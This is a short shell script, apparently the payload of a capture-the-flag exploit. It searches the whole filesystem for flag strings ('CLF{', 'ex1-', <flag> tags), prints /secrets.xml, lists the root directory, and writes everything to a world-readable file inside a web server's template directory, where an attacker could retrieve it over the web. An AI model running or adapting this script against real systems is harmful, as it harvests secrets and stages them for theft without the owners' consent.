#!/bin/sh
OUT=/opt/out/instance/server/default/conf/template/clfA.out
exec > $OUT 2>&1
chmod 644 $OUT
echo "RUN $(date +%s)"
echo "=== files containing CLF{ ==="
grep -rlE "CLF\{" / 2>/dev/null | head -20
echo "=== ALL matches CLF{...} across filesystem ==="
grep -rhoE "CLF\{[^}]+\}" / 2>/dev/null | sort -u | head -30
echo "=== files with 'ex1-' pattern ==="
grep -rlE "ex1-" / 2>/dev/null 2>&1 | head -20
echo "=== all flag elements anywhere ==="
grep -rhoE "<flag[^>]*>[^<]*</flag>" / 2>/dev/null | head -10
echo "=== secrets.xml content ==="
cat /secrets.xml 2>&1
echo
echo "=== all files in / ==="
ls -la / 2>&1
